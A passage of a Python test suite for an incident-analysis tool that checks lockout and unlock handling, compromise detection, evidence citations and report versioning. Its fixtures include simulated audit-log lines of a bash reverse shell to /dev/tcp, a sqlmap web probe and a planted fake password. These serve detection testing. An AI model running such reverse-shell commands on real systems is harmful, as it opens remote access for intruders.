        self.assertIsNone(behaviour.read_behaviour_ro(leg_db))

        # 2) Production analysis persists Stage D tables AND storage_compact preserves them byte-for-byte!
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        src = Path(tmp) / "src"
        build_case(src)
        ed = Path(tmp) / "case" / "entities"
        stream_copy(src, ed)
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})

        dbp = ed / "mapper.db"
        before = behaviour.read_behaviour_ro(dbp)
        self.assertIsNotNone(before)
        self.assertTrue(before["explanations"], "production analysis must persist ev_explanation rows!")

        def _dump_d():
            c = sqlite3.connect(f"file:{dbp.as_posix()}?mode=ro", uri=True)
            try:
                return {t: c.execute(f"SELECT * FROM {t}").fetchall() for t in behaviour.STAGE_D_TABLES}
            finally:
                c.close()

        snap_before = _dump_d()
        storage_compact.compact_mapper_db(ed)
        self.assertEqual(_dump_d(), snap_before,
                         "storage_compact MUST preserve ev_behaviour, ev_origin, ev_explanation byte-for-byte!")

    def test_09_stored_v59_stale_straddling_lockout_regenerates_at_v60(self):
        """Addition #1 (real workbench._report_is_valid_current + incident.Incident().analyze + workspace.read + PDF):
        A stored v59 report and ws_snapshot built with the OLD 18.87 straddling-lockout artifact
        (stale compromise_logon / fabricated t_lock endpoint and wrong counts) -> rejected at v60,
        regenerates cleanly, and refreshed MD/HTML/ws_snapshot/ev_*/PDF show corrected evidence:
        pre ends at 10 (count 2), nothing lands at 30, compromise_logon at actual post-lockout time 50 (count 1)."""
        from voyager import analyzers, mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import pdf_report, temporal, workspace
        from app.services import workbench as wb

        self.assertGreaterEqual(incident.REPORT_VERSION, 60)

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "stale-v59"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"stale-v59","name":"Stale v59"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\seed_v59"}]}', encoding="utf-8")

        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        base_t = 1700040000.0
        rows = [
            # Key account CORP\seed_v59 locked out at +12, post-lockout logon onto web01 at +15 -> exposes svc_v59 at +20!
            (base_t + 12.0, "v59_seed_lk", {
                "t": base_t + 12.0, "sourcetype": "win · sec", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "logon", "account": "CORP\\seed_v59",
                "target": "CORP", "code": "4740 0x0", "result": "locked", "meaning": "account locked out",
                "ip": "198.51.100.66", "src_ip": "198.51.100.66", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "", "raw": "",
            }),
            (base_t + 15.0, "v59_seed_ok", {
                "t": base_t + 15.0, "sourcetype": "win · sec", "host": "web01.example",
                "target_host": "web01.example", "kind": "logon", "account": "CORP\\seed_v59",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.66", "src_ip": "198.51.100.66", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x660", "raw": "",
            }),
            (base_t + 0.0, "v59_ok_0", {
                "t": base_t + 0.0, "sourcetype": "win · sec", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\svc_v59",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.65", "src_ip": "198.51.100.65", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x650", "raw": "requested by CORP\\seed_v59",
            }),
            (base_t + 10.0, "v59_ok_10", {
                "t": base_t + 10.0, "sourcetype": "win · sec", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\svc_v59",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.65", "src_ip": "198.51.100.65", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x650", "raw": "requested by CORP\\seed_v59",
            }),
            (base_t + 30.0, "v59_lock_30", {
                "t": base_t + 30.0, "sourcetype": "win · sec", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "logon", "account": "CORP\\svc_v59",
                "target": "CORP", "code": "4740 0x0", "result": "locked", "meaning": "account locked out",
                "ip": "198.51.100.65", "src_ip": "198.51.100.65", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "", "raw": "requested by CORP\\seed_v59",
            }),
            (base_t + 50.0, "v59_ok_50", {
                "t": base_t + 50.0, "sourcetype": "win · sec", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\svc_v59",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.65", "src_ip": "198.51.100.65", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0x650", "raw": "requested by CORP\\seed_v59",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_w/raw/win__sec", base_t, base_t + 50.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sec')", ("seeds/01_w/raw/win__sec",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"v59_c1", "seeds/01_w/raw/win__sec", base_t + 20.0, "win", "sec", "web01.example",
                 "leak.secret", "user=CORP\\svc_v59 password=V59StalePass99! host=web01.example for=CORP\\seed_v59"),
            )
            con.execute("INSERT INTO pt VALUES (?, '', ?, ?, ?)",
                        ("seeds/01_w/raw/win__sec", len(rows), base_t, base_t + 50.0))
            # Write a STALE v59 ws_snapshot carrying the old 18.87 fabricated straddling-lockout artifact
            con.executescript(workspace.SCHEMA)
            stale_snap = {
                "version": 2, "title": "Stale v59", "keys": ["web01.example"],
                "assessment": {"chains": {"paths": [{"target": "app01.example", "t_end": int(base_t + 30.0), "status": "confirmed"}]}},
            }
            con.execute("INSERT OR REPLACE INTO ws_snapshot VALUES ('snapshot', ?)", (json.dumps(stale_snap),))
        con.close()

        # Write a STALE v59 incident_report.html on disk
        published.path(ed, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="59"><title>Stale v59</title>'
            + (" " * 600) + "</html>",
            encoding="utf-8",
        )

        # Stored v59 MUST NOT be treated as valid current once Stage D bumps REPORT_VERSION to 60!
        self.assertFalse(
            wb._report_is_valid_current(inv, incident.REPORT_VERSION),
            "stored v59 report with stale straddling-lockout evidence must NOT be treated as current at v60!",
        )

        # Regenerate via the real Incident analyzer!
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), ed, {"entities_dir": str(ed), "title": "Refreshed v60"})

        self.assertTrue(wb._report_is_valid_current(inv, incident.REPORT_VERSION))
        html_txt = published.path(ed, "incident_report.html").read_text(encoding="utf-8")
        md_txt = published.path(ed, "incident_report.md").read_text(encoding="utf-8")
        self.assertIn(f'<meta name="voyager-report" content="{incident.REPORT_VERSION}">', html_txt)
        self.assertIn("Severity ", md_txt)

        # Verify refreshed ev_obs/ev_obs_occ + ws_snapshot + PDF carry the corrected witness partition!
        ev = temporal.read_evidence_ro(dbp)
        self.assertIsNotNone(ev)
        pre_obs = [o for o in ev["observations"]
                   if o["kind"] == "logon" and str(o.get("target_val") or "").lower() == "app01.example"
                   and o["outcome"] == temporal.OUTCOME_EFFECT]
        post_obs = [o for o in ev["observations"]
                    if o["kind"] == "compromise_logon" and str(o.get("target_val") or "").lower() == "app01.example"]
        self.assertEqual(len(pre_obs), 1)
        self.assertEqual(len(post_obs), 1)
        self.assertEqual(pre_obs[0]["t1"], base_t + 10.0)
        self.assertEqual(pre_obs[0]["occurrences"][0][:3], (base_t + 0.0, base_t + 10.0, 2))
        self.assertEqual(post_obs[0]["t0"], base_t + 50.0)
        self.assertEqual(post_obs[0]["occurrences"][0][:3], (base_t + 50.0, base_t + 50.0, 1))
        self.assertEqual(ev["hypotheses"][pre_obs[0]["obs_id"]]["status"], "impossible_before")
        self.assertEqual(ev["hypotheses"][post_obs[0]["obs_id"]]["status"], "confirmed")

        snap = workspace.read(ed)
        self.assertIsNotNone(snap)
        self.assertIn("behaviour", snap)
        pdf_html = pdf_report.render_pdf_report("Refreshed v60", snap)
        self.assertIn(f'<meta name="voyager-report" content="{incident.REPORT_VERSION}">', pdf_html)
        self.assertNotIn(str(int(base_t + 30.0)), json.dumps((snap.get("assessment") or {}).get("chains") or {}))

    def test_10_b1_unlock_eliminates_compromise_logon_at_source_and_multi_cycle_lockout(self):
        """18.90 B1 (real incident.prepare -> workspace.save -> workspace.read / temporal.read_evidence_ro / markdown):
          (a) Lockout -> 4767 unlock -> 4624 success on app01:
              NO compromise_logon in ev_obs, NO compromised host, NO chain/at-risk from it,
              and the logons table does NOT flag it as success after lockout.
          (b) Lockout 1 -> unlock -> success 1 on app01 -> lockout 2 -> success 2 on app02 (NO unlock):
              ONLY success 2 is compromise_logon, at its own timestamp."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import temporal, workspace

        def _mk_ev(t, host, account, code, result, meaning, ip, logon_id, kind="logon"):
            return {
                "t": t, "sourcetype": "XmlWinEventLog:Security", "host": host, "target_host": host,
                "kind": kind, "account": account, "target": "CORP", "code": code, "result": result,
                "meaning": meaning, "ip": ip, "src_ip": ip, "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": logon_id, "raw": "",
            }

        def _run(rows):
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            inv = Path(tmp) / "inv"
            ed = inv / "entities"
            ed.mkdir(parents=True)
            (inv / "investigation.json").write_text('{"slug":"b1","name":"B1"}', encoding="utf-8")
            (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_b1"}]}', encoding="utf-8")
            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            auth_store.create(con)
            con.executescript(anom_mod.SCHEMA)
            blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
            with con:
                con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                            ("seeds/01_u/raw/win__sec", min(r[0] for r in rows), max(r[0] for r in rows), len(rows), blob))
                con.execute("INSERT INTO pt VALUES (?, '', ?, ?, ?)",
                            ("seeds/01_u/raw/win__sec", len(rows), min(r[0] for r in rows), max(r[0] for r in rows)))
            con.close()
            res, model, _, _ = incident.prepare(ed)
            workspace.save(ed, res, model, title="B1 Case")
            return dbp, temporal.read_evidence_ro(dbp), workspace.read(ed), incident.markdown("B1 Case", res, model)

        t0 = 1700110000.0
        # (a) Lockout -> unlock -> success on app01
        rows_a = [
            (t0, "b1a_lk", _mk_ev(t0, "dc01.example", "CORP\\user_b1", "4740 0x0", "locked", "account locked out", "198.51.100.31", "")),
            (t0 + 120.0, "b1a_unlk", _mk_ev(t0 + 120.0, "dc01.example", "CORP\\user_b1", "4767 0x0", "success", "account unlocked", "", "", kind="account")),
            (t0 + 300.0, "b1a_ok", _mk_ev(t0 + 300.0, "app01.example", "CORP\\user_b1", "4624 0x0", "success", "logon type 3", "198.51.100.31", "0xa01")),
        ]
        _, ev_a, snap_a, md_a = _run(rows_a)
        self.assertFalse(
            any(o["kind"] == "compromise_logon" for o in ev_a["observations"]),
            f"unlocked post-lockout success must NOT create compromise_logon in ev_obs: {ev_a['observations']}",
        )
        sm_a = (snap_a.get("assessment") or {}).get("summary") or {}
        self.assertEqual(sm_a.get("compromise_count", 0), 0, f"expected 0 compromise_count after unlock: {sm_a}")
        self.assertEqual(sm_a.get("at_risk_count", 0), 0, f"expected 0 at_risk_count after unlock: {sm_a}")
        # Logons table & account profile MUST NOT flag it as success after lockout
        for lr in ((snap_a.get("logons") or {}).get("rows") or ()):
            self.assertFalse(lr.get("after_lock"), f"logons table row must not flag unlocked success as after_lock: {lr}")
        for ap in ((snap_a.get("logons") or {}).get("accounts") or ()):
            self.assertFalse(ap.get("after_lock"), f"account profile must not flag unlocked success as after_lock: {ap}")
        self.assertIn("unlock", md_a.lower())

        # (b) Multi-cycle: lockout 1 -> unlock -> success 1 (app01) -> lockout 2 -> success 2 (app02, NO unlock!)
        rows_b = [
            (t0, "b1b_lk1", _mk_ev(t0, "dc01.example", "CORP\\user_b1", "4740 0x0", "locked", "account locked out", "198.51.100.31", "")),
            (t0 + 120.0, "b1b_unlk1", _mk_ev(t0 + 120.0, "dc01.example", "CORP\\user_b1", "4767 0x0", "success", "account unlocked", "", "", kind="account")),
            (t0 + 300.0, "b1b_ok1", _mk_ev(t0 + 300.0, "app01.example", "CORP\\user_b1", "4624 0x0", "success", "logon type 3", "198.51.100.31", "0xb01")),
            (t0 + 600.0, "b1b_lk2", _mk_ev(t0 + 600.0, "dc01.example", "CORP\\user_b1", "4740 0x0", "locked", "account locked out", "198.51.100.32", "")),
            (t0 + 900.0, "b1b_ok2", _mk_ev(t0 + 900.0, "app02.example", "CORP\\user_b1", "4624 0x0", "success", "logon type 3", "198.51.100.32", "0xb02")),
        ]
        _, ev_b, _, _ = _run(rows_b)
        comp_b = [o for o in ev_b["observations"] if o["kind"] == "compromise_logon"]
        self.assertEqual(len(comp_b), 1, f"expected ONLY the second post-lockout success as compromise_logon, got {comp_b}")
        self.assertEqual(str(comp_b[0].get("target_val") or "").lower(), "app02.example")
        self.assertEqual(comp_b[0]["t0"], t0 + 900.0)
        self.assertFalse(
            any(o["kind"] == "compromise_logon" and str(o.get("target_val") or "").lower() == "app01.example"
                for o in ev_b["observations"]),
            "unlocked first success on app01 must stay plain logon, NOT compromise_logon!",
        )

    def test_11_b2_same_sourcetype_two_target_hosts_is_one_independent_source_not_strong(self):
        """18.90 B2 (real incident.prepare -> workspace.save -> workspace.read / behaviour.read_behaviour_ro):
        Two compromise_logons on two different target hosts from ONE sourcetype = 1 independent source,
        confidence MUST NOT be strong, and title MUST NOT be 'Confirmed'."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "inv"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"b2","name":"B2"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_b2"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700120000.0
        rows = [
            (t0, "b2_lk", {
                "t": t0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "logon", "account": "CORP\\user_b2",
                "target": "CORP", "code": "4740 0x0", "result": "locked", "meaning": "account locked out",
                "ip": "198.51.100.44", "src_ip": "198.51.100.44", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "", "raw": "",
            }),
            (t0 + 120.0, "b2_ok1", {
                "t": t0 + 120.0, "sourcetype": "XmlWinEventLog:Security", "host": "app01.example",
                "target_host": "app01.example", "kind": "logon", "account": "CORP\\user_b2",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.44", "src_ip": "198.51.100.44", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0xc01", "raw": "",
            }),
            (t0 + 240.0, "b2_ok2", {
                "t": t0 + 240.0, "sourcetype": "XmlWinEventLog:Security", "host": "db01.example",
                "target_host": "db01.example", "kind": "logon", "account": "CORP\\user_b2",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.44", "src_ip": "198.51.100.44", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0xc02", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_b2/raw/win__sec", t0, t0 + 240.0, len(rows), blob))
            con.execute("INSERT INTO pt VALUES (?, '', ?, ?, ?)",
                        ("seeds/01_b2/raw/win__sec", len(rows), t0, t0 + 240.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="B2 Case")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"two target hosts from ONE sourcetype must be 1 independent source, got {lead}")
        self.assertNotEqual(lead.get("confidence"), "strong",
                            f"single sourcetype must NOT get confidence 'strong': {lead}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"),
                         f"single sourcetype must NOT be titled 'Confirmed': {lead}")
        ro = behaviour.read_behaviour_ro(dbp)
        comp_exp = next(e for e in ro["explanations"] if e["kind"] == "compromise")
        self.assertEqual(comp_exp["independent_sources"], 1)

    def test_12_b3_citations_only_effect_episodes_and_no_slice_cap(self):
        """18.90 B3 (real incident.prepare -> workspace.save -> behaviour.read_behaviour_ro):
        supporting_eps and benign contradiction citations MUST list ONLY episodes containing effect
        observations (never unrelated episodes) and ALL of them (zero [:4] slice cap!)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "inv"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"b3","name":"B3"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.50"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700130000.0
        with con:
            # 5 distinct high-severity effect episodes across 5 distinct sources chained via real Stage C
            # `enables` hops on host srv01.example (20 minutes apart -> 5 distinct episodes E1..E5)
            for i in range(1, 6):
                run_i = f"seeds/01_b3/raw/os{i}__audit"
                con.execute("INSERT INTO anom_run VALUES (?, ?, 'audit')", (run_i, f"os{i}"))
                con.execute(
                    "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                    (f"b3_{i}".encode(), run_i, t0 + i * 1200.0, f"os{i}", "audit", "srv01.example", "unix.revshell",
                     f'type=EXECVE msg=audit({t0 + i * 1200.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.50/444{i} 0>&1"'),
                )
            # Plus 1 unrelated low-severity probing/info episode (must NOT be cited as an effect episode!)
            run_u = "seeds/01_b3/raw/webu__access"
            con.execute("INSERT INTO anom_run VALUES (?, 'webu', 'access')", (run_u,))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"b3_probe", run_u, t0 + 9000.0, "webu", "access", "probe01.example", "web.scan",
                 '198.51.100.50 - - [x] "GET /wp-login.php HTTP/1.1" 404 120 "-" "sqlmap/1.7"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 6, ?, ?)", ("seeds/01_b3/raw/os1__audit", t0, t0 + 9000.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="B3 Case")
        snap = workspace.read(ed)
        ro = behaviour.read_behaviour_ro(dbp)
        probe_eps = {e["id"] for e in (snap.get("episodes") or ()) if "probe01.example" in (e.get("hosts") or ())}
        eff_eps = {e["id"] for e in (snap.get("episodes") or ()) if "srv01.example" in (e.get("hosts") or ())}
        self.assertEqual(len(eff_eps), 5, f"expected 5 distinct effect episodes, got {eff_eps}")

        comp_exp = next(e for e in ro["explanations"] if e["kind"] == "compromise")
        sup_eps = set(json.loads(comp_exp["supporting_eps_json"]))
        self.assertTrue(eff_eps.issubset(sup_eps), f"all 5 effect episodes must be cited (no [:4] cap): {sup_eps}")
        self.assertFalse(probe_eps & sup_eps, f"unrelated non-effect episode must NOT be cited: {probe_eps & sup_eps}")
        benign_exp = next(e for e in ro["explanations"] if e["kind"] == "benign")
        ben_c = " ".join(json.loads(benign_exp["contradictions_json"]))
        for eid in eff_eps:
            self.assertIn(eid, ben_c, f"benign contradiction dropped episode {eid} ([:4] cap?): {ben_c}")

    def test_13_b4_alternatives_only_when_credible_and_cred_access_exfil_contradict_benign(self):
        """18.90 B4 (behaviour.build_behaviour_and_hypotheses):
          - Every observed effect kind (including cred_access and exfil) contradicts benign!
          - A rival with 0 observed effects and 0 independent sources is NEVER listed in alternatives."""
        from voyager.analyzers.incident import behaviour, temporal

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        sqlite3.connect(ed / "mapper.db").close()

        t0 = 1700140000.0
        for kind_eff, summ in (("cred_access", "LSASS credential dump"), ("exfil", "Archive uploaded to external IP")):
            ev_m = {
                "anchor_id": "O1",
                "observations": [
                    {"obs_id": "O1", "kind": kind_eff, "subject_typ": "host", "subject_val": "srv01.example",
                     "target_typ": "host", "target_val": "srv01.example", "host": "srv01.example",
                     "source": "os · audit", "time_kind": "point", "t0": t0, "t1": t0,
                     "proof_refs": ["hit:1"], "outcome": temporal.OUTCOME_EFFECT, "summary": summ},
                ],
                "aliases": [], "links": [],
                "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
            }
            out = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_m, {})
            ben = next(e for e in out["explanations"] if e["kind"] == "benign")
            self.assertTrue(json.loads(ben["contradictions_json"]),
                            f"observed effect kind '{kind_eff}' MUST contradict benign! got {ben}")
            self.assertEqual(ben["verdict"], "eliminated")
            self.assertEqual(out["alternatives"], [],
                             f"eliminated/0-effect rival must NOT appear in Credible alternatives: {out['alternatives']}")

    def test_14_b5_lead_line_names_principal_or_host_and_episodes_plus_unknown_separating_fact(self):
        """18.90 B5 (real incident.prepare -> workspace.save -> workspace.read / markdown):
          - Compromise lead line names the principal and/or host plus episode id(s), NOT a generic title.
          - Unknown verdict keeps 'Unknown — the logs do not separate ...' and adds the separating fact."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, temporal, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "inv"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"b5","name":"B5"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.55"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700150000.0
        with con:
            con.execute("INSERT INTO anom_run VALUES (?, 'os', 'audit')", ("seeds/01_b5/raw/os__audit",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"b5_1", "seeds/01_b5/raw/os__audit", t0, "os", "audit", "app09.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.55/4444 0>&1"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_b5/raw/os__audit", t0, t0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="B5 Case")
        snap = workspace.read(ed)
        lead_line = (snap.get("behaviour") or {}).get("lead_line") or ""
        self.assertIn("app09.example", lead_line,
                      f"lead line must name affected host/principal, not a bare generic title: {lead_line!r}")
        self.assertRegex(lead_line, r"\bE\d+\b", f"lead line must cite episode id(s): {lead_line!r}")

        # Unknown tie: must keep 'Unknown — the logs do not separate' AND state the separating fact!
        ev_tie = {
            "anchor_id": "T1",
            "observations": [
                {"obs_id": "T1", "kind": "attempt", "subject_typ": "ip", "subject_val": "198.51.100.56",
                 "target_typ": "host", "target_val": "web09.example", "host": "web09.example",
                 "source": "web · access", "time_kind": "point", "t0": t0, "t1": t0,
                 "proof_refs": ["hit:1"], "outcome": temporal.OUTCOME_ATTEMPT_SENT, "summary": "Web probe"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out_u = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_tie, {})
        self.assertTrue(out_u["lead_line"].startswith("Unknown — the logs do not separate"))
        self.assertIn("separate them", out_u["lead_line"].lower(),
                      f"unknown lead line must add the separating fact when known: {out_u['lead_line']!r}")

    def test_15_minors_v61_unpulled_error_not_silent_account_peer_type_and_digest_single_snapshot(self):
        """18.90 Minors + REPORT_VERSION 61:
          - REPORT_VERSION >= 61 (stored v60 rejected).
          - Error in _unpulled surfaces as incomplete coverage (never silently returns 0).
          - Account 'entity' query uses 'account' peer cohort from ent_bin (not 'host' peers).
          - the digest's own analysis calls workspace.snapshot once."""
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour, workspace as ws_mod
        from voyager.sources import digest_fallback

        self.assertGreaterEqual(incident.REPORT_VERSION, 61)

        # 1) Error inside _unpulled must surface as incomplete coverage (not silently swallowed!)
        with mock.patch.object(incident, "_unpulled", side_effect=RuntimeError("unpulled probe failed")):
            cov_w, cov_r, cov_inc = behaviour._coverage_summary({"pulled": [], "coverage": {}})
        self.assertTrue(cov_inc)
        self.assertEqual(cov_w, "incomplete")
        self.assertIn("unpulled", cov_r.lower())

        # 2) 'entity' query for an account uses 'account' peer cohort from ent_bin (NOT 'host'!)
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        t_ev = 1700160000.0
        b_ev = int(t_ev // 60) * 60
        run_id = "seeds/01_m/raw/win__sec"
        with con:
            # 4 account peers (low=5) vs 5 host peers (high=1000) -> account query with total=50 is RARE vs accounts, NOT vs hosts!
            for h_off in (5, 4, 3, 2, 1):
                bp = b_ev - h_off * 3600
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\acct_big', ?, 10)", (run_id, bp))
                for ai in range(1, 5):
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', ?, ?, 1)", (run_id, f"corp\\acct_p{ai}", bp))
                for hi in range(1, 6):
                    con.execute("INSERT INTO ent_bin VALUES (?, '', 'host', ?, ?, 200)", (run_id, f"host_p{hi}.example", bp))
        con.close()
        ev_m = {
            "anchor_id": "A1", "observations": [], "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out_m = behaviour.build_behaviour_and_hypotheses(
            ed, {}, {"steps": [], "context": [], "creds": []}, ev_m,
            {"episodes": [{"id": "E1", "t": t_ev, "key_entities": ["CORP\\acct_big"], "hosts": []}]},
        )
        self.assertEqual(len(out_m["behaviour"]), 1)
        self.assertEqual(out_m["behaviour"][0]["peer_count"], 5,
                         f"expected 5 account peers (not host peers): {out_m['behaviour'][0]}")
        self.assertEqual(out_m["behaviour"][0]["is_rare"], 1,
                         f"acct_big (50 vs 4 peers at 5) must be rare against account cohort: {out_m['behaviour'][0]}")

        # 3) the digest's own analysis calls workspace.snapshot once, also when it raises, and says so
        with mock.patch.object(incident, "prepare", return_value=({"findings": [], "logons": {"rows": []}}, {"steps": [], "creds": [], "keys": [], "context": []}, [], [])), \
                mock.patch.object(incident, "markdown", return_value="# Report\n\n## What happened"), \
                mock.patch.object(ws_mod, "snapshot", side_effect=RuntimeError("boom")) as m_snap:
            parts = digest_fallback.analyze_parts(ed, {}, 0.0)
        self.assertEqual(m_snap.call_count, 1, f"the digest's own analysis called workspace.snapshot {m_snap.call_count} times")
        self.assertIn("RuntimeError in snapshot", "\n".join(parts["lines"]))

    def test_16_1891_unified_principal_unlock_decision_and_cross_domain_counter_case(self):
        """18.91 (REPORT_VERSION 62): ONE unlock decision, ONE PrincipalResolver identity across
        temporal.extract_production_evidence, auth.report.analyse, logons.after_failures/steps,
        workspace._account_profiles/_assess_exposure_and_compromise, and behaviour/markdown.
          - Same principal named differently on 4767 (bare user_x + domain CORP, or user_x@corp.example):
            NO compromise_logon, logons row NOT after_lock, NO 'after a lockout' in auth.valid,
            at_risk_count == 0, compromise_count == 0, lead cites unlock.
          - Counter-case: 4767 unlock for a DIFFERENT domain (OTHER\\user_x / user_x@other.example):
